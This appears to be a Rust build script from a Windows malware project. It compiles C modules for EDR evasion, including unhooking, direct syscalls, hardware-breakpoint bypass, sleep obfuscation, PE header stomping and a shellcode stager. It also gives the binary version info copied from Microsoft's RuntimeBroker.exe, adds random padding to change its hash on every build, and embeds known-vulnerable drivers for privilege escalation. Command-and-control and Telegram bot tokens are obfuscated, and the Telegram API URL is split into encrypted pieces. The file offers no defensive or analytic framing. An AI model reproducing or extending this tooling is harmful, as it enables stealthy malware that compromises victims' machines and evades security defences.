// build.rs - Compile native C stealth code, set Windows subsystem,
//            add PE resources (version info + icon), generate random padding,
//            and encrypt secrets from secrets.conf into const byte arrays.

fn main() {
    let target = std::env::var("TARGET").unwrap_or_default();
    
    if target.contains("windows") {
        // ΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉ
        // 1. Compile all native C modules into a single static library
        //    Pure C ΓÇö no g++ dependency required for cross-compilation.
        // ΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉ
        cc::Build::new()
            .file("src/native/c/ghoststack.c")
            .file("src/native/c/hwbp_bypass.c")
            .file("src/native/c/unhook.c")
            .file("src/native/c/direct_syscalls.c")
            .file("src/native/c/peb_resolver.c")
            .file("src/native/c/foliage_sleep.c")
            .file("src/native/c/pe_header_stomper.c")
            .file("src/native/c/bof_crash_guard.c")
            .file("src/native/c/shellcode_stager.c")
            .include("src/native/c")
            .flag_if_supported("-std=c11")
            .flag_if_supported("/std:c11")
            .warnings(false)
            .compile("ztl_native_v2");
        
        // For MinGW/GNU: compile the ASM stubs (GAS syntax)
        if target.contains("gnu") {
            cc::Build::new()
                .file("src/native/syscalls.S")
                .compile("ztl_syscalls");
            
            // GhostStack ASM stubs (GAS syntax)
            cc::Build::new()
                .file("src/native/asm/ghoststack.S")
                .compile("ztl_ghoststack");
            
            // Note: GCC automatically marks the .tram section with PE execute
            // characteristics (CNT_CODE|MEM_EXECUTE|MEM_READ) because it contains
            // code placed via __attribute__((section(".tram"))). No extra linker
            // flags are needed for that.
            //
            // However, we must prevent the linker from GC-discarding .tram since
            // it is only referenced via a cast function pointer (no direct call
            // from .text that the linker can trace statically).
            println!("cargo:rustc-link-arg=-Wl,--no-gc-sections");

            // DEV MODE: commented out - this forces GUI subsystem at linker level, hides terminal
            // println!("cargo:rustc-link-arg=-Wl,--subsystem,windows");

        } else {
            // DEV MODE: commented out - forces GUI subsystem, hides terminal
            // println!("cargo:rustc-link-arg=/SUBSYSTEM:WINDOWS");
            // println!("cargo:rustc-link-arg=/ENTRY:mainCRTStartup");
        }

        
        // ΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉ
        // 2. PE Resource Spoofing (version info)
        // Makes binary look like legitimate Windows software
        // ΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉ
        let mut res = winres::WindowsResource::new();
        res.set("OriginalFilename", "RuntimeBroker.exe");
        res.set("FileDescription", "Runtime Broker");
        res.set("ProductName", "Microsoft\u{00AE} Windows\u{00AE} Operating System");
        res.set("CompanyName", "Microsoft Corporation");
        res.set("LegalCopyright", "\u{00A9} Microsoft Corporation. All rights reserved.");
        res.set("FileVersion", "10.0.26100.1");
        res.set("ProductVersion", "10.0.26100.1");
        res.set("InternalName", "RuntimeBroker.exe");
        // Ignore errors on cross-compilation (windres may not be available)
        let _ = res.compile();
    }
    
    // ΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉ
    // 3. Generate random padding (changes binary hash every build)
    // ΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉ
    generate_padding();
    
    // ΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉ
    // 4. Encrypt secrets from secrets.conf into const byte arrays
    //    Plaintext tokens NEVER appear in the binary.
    // ΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉ
    encrypt_secrets();
    
    println!("cargo:rerun-if-changed=build.rs");
    println!("cargo:rerun-if-changed=secrets.conf");
    println!("cargo:rerun-if-changed=src/native/c/ghoststack.c");
    println!("cargo:rerun-if-changed=src/native/c/ghoststack.h");
    println!("cargo:rerun-if-changed=src/native/asm/ghoststack.S");
    println!("cargo:rerun-if-changed=src/native/asm/ghoststack_masm.asm");
    println!("cargo:rerun-if-changed=src/native/c/hwbp_bypass.c");
    println!("cargo:rerun-if-changed=src/native/c/hwbp_bypass.h");
    println!("cargo:rerun-if-changed=src/native/c/unhook.c");
    println!("cargo:rerun-if-changed=src/native/c/direct_syscalls.c");
    println!("cargo:rerun-if-changed=src/native/c/peb_resolver.c");
    println!("cargo:rerun-if-changed=src/native/c/peb_resolver.h");
    println!("cargo:rerun-if-changed=src/native/c/foliage_sleep.c");
    println!("cargo:rerun-if-changed=src/native/c/foliage_sleep.h");
    println!("cargo:rerun-if-changed=src/native/c/pe_header_stomper.c");
    println!("cargo:rerun-if-changed=src/native/c/bof_crash_guard.c");
    println!("cargo:rerun-if-changed=src/native/c/shellcode_stager.c");

    // ── Driver payload embedding (src/privesc/driver/) ──────────────────
    // Drop .sys files here → they get compiled into the binary automatically.
    // cfg flags enable conditional include_bytes!() in embedded_drivers.rs.
    let driver_dir = std::path::PathBuf::from(
        std::env::var("CARGO_MANIFEST_DIR").unwrap_or_default()
    ).join("src").join("privesc").join("driver");

    for (filename, cfg_flag) in &[
        ("rtcore64.sys",   "has_rtcore64_payload"),
        ("warsaw_pm.sys",  "has_warsaw_payload"),
        ("dbutil_2_3.sys", "has_dbutil_payload"),
        ("ztldrv.sys",     "has_ztldrv_payload"),
        ("vulndriver.sys", "has_vulndriver_payload"),
    ] {
        let path = driver_dir.join(filename);
        if path.exists() {
            println!("cargo:rustc-cfg={}", cfg_flag);
            println!("cargo:rerun-if-changed={}", path.display());
        }
    }
    println!("cargo:rerun-if-changed={}", driver_dir.display());
}

/// Generate random padding data that gets embedded in the binary.
/// Every build produces a different SHA-256 hash.
fn generate_padding() {
    use rand::Rng;
    use std::fs;
    
    let out_dir = std::env::var("OUT_DIR").unwrap();
    let mut rng = rand::thread_rng();
    
    // Generate 64KB-128KB of random padding
    let size = rng.gen_range(65536usize..131072);
    let padding: Vec<u8> = (0..size).map(|_| rng.gen()).collect();
    
    let path = format!("{}/build_padding.bin", out_dir);
    fs::write(&path, &padding).expect("Failed to write padding");
}

// ΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉ
// COMPILE-TIME SECRET ENCRYPTION
//
// Architecture:
//   secrets.conf (plaintext, gitignored, developer-only)
//       Γåô  build.rs reads at compile time
//   derive_key(SALT, field_name) ΓåÆ unique XOR keystream per field
//       Γåô  XOR encrypt each value
//   $OUT_DIR/secrets_gen.rs (const byte arrays, never on disk as plaintext)
//       Γåô  include!() in config.rs
//   Runtime decryption with identical derive_key()
//
// Anti-reverse-engineering properties:
//   1. Plaintext NEVER appears as string literals in the binary
//   2. Each field uses a DIFFERENT keystream (can't XOR-crib between fields)
//   3. The salt is in build.rs which is NOT shipped with the binary
//   4. build.rs is the developer's source ΓÇö if they have that, they
//      already have secrets.conf, so no information is lost
// ΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉΓòÉ

/// 32-byte salt ΓÇö looks like random noise to a reverse engineer.
/// This constant lives ONLY in build.rs (not shipped in the binary).
/// The same salt MUST be duplicated in config.rs for decryption.
const SALT: [u8; 32] = [
    0x7a, 0x1f, 0x3c, 0x8e, 0x52, 0xd4, 0xa9, 0x6b,
    0xe3, 0x17, 0x90, 0xf5, 0x2d, 0x48, 0xbc, 0x63,
    0x91, 0x0a, 0xd7, 0x5e, 0x34, 0xc8, 0x76, 0xab,
    0x1c, 0xe9, 0x45, 0x82, 0xf0, 0x3b, 0x69, 0xd1,
];

/// Derive a deterministic keystream from salt + field name.
/// Uses FNV-1a to seed a splitmix64 PRNG for the keystream.
/// No external crates needed ΓÇö pure arithmetic.
fn derive_key(salt: &[u8], field: &[u8], length: usize) -> Vec<u8> {
    // FNV-1a hash of salt + field ΓåÆ 64-bit seed
    let mut state: u64 = 0xcbf29ce484222325; // FNV offset basis
    for &b in salt.iter().chain(field.iter()) {
        state ^= b as u64;
        state = state.wrapping_mul(0x100000001b3); // FNV prime
    }
    
    // Generate keystream using splitmix64 PRNG
    let mut key = Vec::with_capacity(length);
    while key.len() < length {
        state = state.wrapping_add(0x9e3779b97f4a7c15);
        let mut z = state;
        z = (z ^ (z >> 30)).wrapping_mul(0xbf58476d1ce4e5b9);
        z = (z ^ (z >> 27)).wrapping_mul(0x94d049bb133111eb);
        z ^= z >> 31;
        key.extend_from_slice(&z.to_le_bytes());
    }
    key.truncate(length);
    key
}

/// XOR-encrypt a plaintext value with a field-specific keystream.
fn encrypt_field(plaintext: &[u8], field_name: &str) -> Vec<u8> {
    let keystream = derive_key(&SALT, field_name.as_bytes(), plaintext.len());
    plaintext.iter()
        .zip(keystream.iter())
        .map(|(&p, &k)| p ^ k)
        .collect()
}

/// Format a byte slice as a Rust const array declaration.
fn bytes_to_const(name: &str, data: &[u8]) -> String {
    let bytes_str: Vec<String> = data.iter().map(|b| format!("0x{:02x}", b)).collect();
    format!(
        "const {}: [u8; {}] = [{}];",
        name,
        data.len(),
        bytes_str.join(", ")
    )
}

/// Read secrets.conf, encrypt each field, write $OUT_DIR/secrets_gen.rs.
fn encrypt_secrets() {
    use std::fs;
    use std::collections::HashMap;
    
    let out_dir = std::env::var("OUT_DIR").unwrap();
    let conf_path = "secrets.conf";
    
    // Parse secrets.conf
    let mut secrets: HashMap<String, String> = HashMap::new();
    if let Ok(content) = fs::read_to_string(conf_path) {
        for line in content.lines() {
            let line = line.trim();
            if line.is_empty() || line.starts_with('#') {
                continue;
            }
            if let Some((key, value)) = line.split_once('=') {
                secrets.insert(key.trim().to_string(), value.trim().to_string());
            }
        }
    } else {
        // No secrets.conf ΓÇö emit empty placeholders so it still compiles
        eprintln!("cargo:warning=secrets.conf not found ΓÇö using empty placeholders");
    }
    
    let get = |key: &str| -> String {
        secrets.get(key).cloned().unwrap_or_default()
    };
    
    // Encrypt each field with its unique keystream
    let enc_t1 = encrypt_field(get("t1").as_bytes(), "t1");
    let enc_t2 = encrypt_field(get("t2").as_bytes(), "t2");
    let enc_c1 = encrypt_field(get("c1").as_bytes(), "c1");
    let enc_c2 = encrypt_field(get("c2").as_bytes(), "c2");
    let enc_na = encrypt_field(get("na").as_bytes(), "na");
    let enc_c2_token = encrypt_field(get("c2_token").as_bytes(), "c2_token");
    
    // Telegram URL parts ΓÇö pre-split and individually encrypted
    let url_parts = ["https://", "api.", "telegram.", "org/", "bot"];
    let mut url_consts = Vec::new();
    for (i, part) in url_parts.iter().enumerate() {
        let field_name = format!("tu{}", i);
        let enc = encrypt_field(part.as_bytes(), &field_name);
        url_consts.push(bytes_to_const(
            &format!("ENC_TU{}", i),
            &enc,
        ));
    }
    
    // Generate the Rust source file
    let generated = format!(
        r#"// AUTO-GENERATED by build.rs ΓÇö DO NOT EDIT
// Encrypted secrets from secrets.conf
// Plaintext values do NOT exist anywhere in this binary.

{t1}
{t2}
{c1}
{c2}
{na}
{c2_token}
{url_parts}
#[allow(dead_code)]
const URL_PART_COUNT: usize = {url_count};
"#,
        t1 = bytes_to_const("ENC_T1", &enc_t1),
        t2 = bytes_to_const("ENC_T2", &enc_t2),
        c1 = bytes_to_const("ENC_C1", &enc_c1),
        c2 = bytes_to_const("ENC_C2", &enc_c2),
        na = bytes_to_const("ENC_NA", &enc_na),
        c2_token = bytes_to_const("ENC_C2_TOKEN", &enc_c2_token),
        url_parts = url_consts.join("\n"),
        url_count = url_parts.len(),
    );
    
    let gen_path = format!("{}/secrets_gen.rs", out_dir);
    fs::write(&gen_path, generated).expect("Failed to write secrets_gen.rs");
}
